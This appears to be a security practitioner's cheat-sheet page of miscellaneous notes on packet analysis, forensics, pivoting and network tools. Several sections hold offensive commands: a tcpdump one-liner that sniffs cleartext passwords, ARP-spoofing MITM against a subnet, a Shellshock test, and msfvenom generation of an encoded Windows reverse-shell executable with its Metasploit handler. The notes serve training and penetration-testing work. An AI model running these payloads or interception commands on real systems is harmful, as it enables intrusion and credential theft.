# compilers notes

{% hint style="info" %}
These are the compiler's own miscellaneous notes, used frequently for analysis and hands-on work. They occupy the note-taking section at the end of the original book.
{% endhint %}

## Working with PCAPs

Search through multiple pcaps at once, then merge the results into one file based on your BPF filter:

```bash
for i in *; do ngrep -W byline -O /desired/output/directory/traffic$i.pcap -qI $i host 192.168.1.1; done
cd /desired/output/directory
mergecap -w desiredname.pcap traffic*.pcap
```

## Windows psexec remote command prompt

Download Sysinternals from Microsoft, then from the folder:

```
psexec.exe \\targetIP -u username -p password cmd.exe
```

This may work without the username/password options if your computer is part of the domain.

## Mounting with dd

```bash
# Create an image
dd if=/dev/sda of=/mnt/nfs/backup/harddrive.img
# Check the file system
file harddrive.dd
# Mount read-only
mount -o ro ./harddriveimage.dd /mnt
# Unmount
umount /mnt
# Restore
dd if=/mnt/mybackup.ddimg of=/dev/sda
```

Always make working and original copies first.

## Renaming multiple files and serving a directory

```bash
counter=0
for i in ./webstats.php*; do mv $i ./webstats$counter.html; counter=$((counter+1)); done
python3 -m http.server 80
```

## SCP

```bash
scp /path/to/file user@1.1.1.1:/path/to/dest
scp user@1.1.1.1:/path/to/file /path/to/dest
```

## SSH pivoting and proxying

```bash
# Local port forward through a pivot
ssh -L 127.0.0.1:445:10.10.9.159:445 acmeadmin@10.10.8.4
#         local ip/port : target ip/port       pivot user @ pivot IP

# SOCKS proxy via proxychains (configure /etc/proxychains.conf; default port 9050)
ssh -D 127.0.0.1:9050 root@10.0.0.1
proxychains nmap -n 9050 10.0.0.1
```

## Nmap one-liners

```bash
# Scan for port 22 and build a list of responding IPs
nmap -n -p 22 -Pn --open 192.168.119.133 | grep report | cut -d " " -f5 > /tmp/ipaddr.list
```

## tcpdump: bit masking by TCP flags

```
CWR | ECE | URG | ACK | PSH | RST | SYN | FIN
```

| Flags set   | Hex    | Meaning  |
| ----------- | ------ | -------- |
| `0000 0010` | `0x02` | SYN      |
| `0001 0010` | `0x12` | SYN/ACK  |
| `0001 1000` | `0x18` | PUSH/ACK |
| `0001 0001` | `0x11` | FIN/ACK  |

```bash
tcp[13] = 0x02              # only SYN packets (exclusive)
tcp[13] & 0x02 = 0x02       # SYN set, don't care about other flags (inclusive)
tcp[13] & 0x0f = 0x02       # at least SYN, but NOT PSH/RST/FIN; don't care about CWR/ECE/URG/ACK
tcp[12] & 0x0f > 0x50       # TCP header length greater than 5x4 = 20 bytes
tcp[13] & 0x14 != 0         # any flags, but at least ACK or RST must be set

# IP options
ip[0] & 0x0f = 5            # packets without IP options
ip[0] & 0x0f > 5            # packets with IP options
```

The mask means "I only care about the bits specified in the mask." See [Berkeley Packet Filters](file:///2406217/blue-team-tools/berkeley-packet-filters.md).

### tcpdump capture one-liners

```bash
# Capture to a timestamped file
tcpdump -i eth1 -s0 -v -w /tmp/capture_`date +%d_%m_%Y__%H_%I_%S`.pcap

# Top 10 talkers (capture 2000 packets)
tcpdump -tnn -c 2000 -i eth0 | awk -F "." '{print $1"."$2"."$3"."$4}' | sort | uniq -c | sort -nr | awk '$1 > 10'

# Only ICMP echo requests
tcpdump -nni eth0 -e 'icmp[icmptype] == 8'

# Sniff cleartext credentials across common protocols
tcpdump -i eth0 port http or port smtp or port imap or port pop3 -l -A | egrep -i 'pass=|pwd=|log=|login=|user=|username=|pw=|passw=|passwd=|password=|pass:|user:|username:|password:|login:'

# All traffic except from a certain host
tcpdump -n -i eth0 -w data.pcap -v 'tcp or udp and not host 192.168.1.2'
```

## tshark one-liners

```bash
# DNS query and response fields
tshark -r newcarve.pcap -Y "udp.srcport == 53" -n -T fields -e dns.qry.name -e dns.resp.addr

# HTTP user agents
tshark -n -r snort.log.1425686433 -Y http -T fields -e http.user_agent

# Export just the payloads of a TCP stream
tshark -nr 2015-03-04.pcap -q -z follow,tcp,ascii,<stream-number>

# Find HTTP POSTs containing "password"
tshark -r test.pcap -Y 'http.request.method == POST and tcp contains "password"' | grep password

# Dump ICMP payloads to hex, then decode in Python
tshark -r infile -Y icmp -T fields -e data | tr -d '\n' > hex.txt
```

```python
import codecs
file1 = open('hex.txt','r').read()
file1 = bytes.fromhex(file1).decode('ISO-8859-1')  # or utf-8
print(file1)
```

## Finding recently modified files

```bash
# Recursively list, most recently changed first
find /etc -type f -printf '%TY-%Tm-%Td %TT %p\n' | sort -r

# Modified in the last 60 minutes
find /target_directory -type f -mmin -60

# Modified in the last 2 days
find /target_directory -type f -mtime -2

# ...no more than 3 levels deep
find /target_directory -type f -mtime -2 -depth -3

# In the last 7 days but not the last 3
find /target_directory -type f -mtime -7 ! -mtime -3

# With file attributes
find /target_directory -type f -mmin -60 -exec ls -al {} \;
```

## Python base64 decoding script

```python
#!/usr/bin/env python3
import base64
x = input('Enter the b64 string you wish to decode: ')
b64string = base64.b64decode(x.encode())
print(str(b64string)[2:-1])
```

## /etc/shadow hash types

| Prefix | Algorithm                         |
| ------ | --------------------------------- |
| `$1$`  | MD5                               |
| `$2a$` | Blowfish                          |
| `$2y$` | Blowfish (correct 8-bit handling) |
| `$5$`  | SHA-256                           |
| `$6$`  | SHA-512                           |

## Alternate Data Streams (ADS)

```
dir /R
```

## Shellshock test

```bash
env x='() { :;}; echo vulnerable' bash -c 'echo this is a test'
```

## Volatility

```bash
volatility -f flag4.raw psxview
volatility -f flag4.raw --pid=1288 cmdline
volatility -f flag4.raw memdump -p 1288 -D dir/
# Open the dump in a hex editor to see what the process did
```

## OpenVAS setup (Kali)

```bash
apt-get update && apt-get dist-upgrade
apt-get install openvas
openvas-setup
openvas-check-setup
openvasmd --create-user=admin --role=Admin
openvasmd --user=admin --new-password=admin
openvas-start        # web UI at https://127.0.0.1:9392
```

## Ettercap / arpspoof (lab MITM)

```bash
# Enable IP forwarding
echo 1 > /proc/sys/net/ipv4/ip_forward

# Ettercap, whole subnet
ettercap -T -M arp:remote //192.168.119.0/24

# Same with arpspoof
arpspoof -t 192.168.1.1 192.168.1.2 & >/dev/null
arpspoof -t 192.168.1.2 192.168.1.1 & >/dev/null

# Then capture with wireshark/tcpdump; fingerprint with p0f
p0f -i eth0 -o /tmp/p0f.pcap
```

## Metasploit payload generation

```bash
# Create an exe payload with msfvenom
msfvenom -a x86 --platform windows -p windows/shell/reverse_tcp LHOST=192.168.1.101 LPORT=3333 -b "\x00" -e x86/shikata_ga_nai -f exe -o /tmp/1.exe

# Set up the handler
msfconsole -q
msf > use exploit/multi/handler
msf exploit(handler) > set payload windows/shell/reverse_tcp
msf exploit(handler) > set LHOST 172.16.104.130
msf exploit(handler) > set LPORT 3333
msf exploit(handler) > exploit
```

Other payloads: `php/meterpreter/bind_tcp`, `linux/x86/shell_reverse_tcp`.

## SMTP commands

| Command      | Function                                                                 |
| ------------ | ------------------------------------------------------------------------ |
| `HELO`       | Client identifies itself, usually with a domain name                     |
| `EHLO`       | Server identifies support for Extended SMTP (ESMTP) commands             |
| `MAIL FROM`  | Identifies the sender                                                    |
| `RCPT TO`    | Identifies the recipients                                                |
| `TURN`       | Client and server switch roles without a new connection                  |
| `ATRN`       | Authenticated TURN; must be rejected if the session is not authenticated |
| `SIZE`       | Server indicates the maximum message size supported                      |
| `ETRN`       | Server requests that another server send queued mail                     |
| `PIPELINING` | Send a stream of commands without waiting for each response              |
| `CHUNKING`   | ESMTP replacement for DATA; sends a `BDAT` command with the byte count   |
| `DATA`       | Initiates transfer of message content                                    |
| `DSN`        | ESMTP delivery status notifications                                      |
| `RSET`       | Nullifies the transaction and resets the buffer                          |
| `VRFY`       | Verifies a mailbox is available (off by default in Exchange)             |
| `HELP`       | Returns the supported commands                                           |
| `QUIT`       | Terminates the session                                                   |
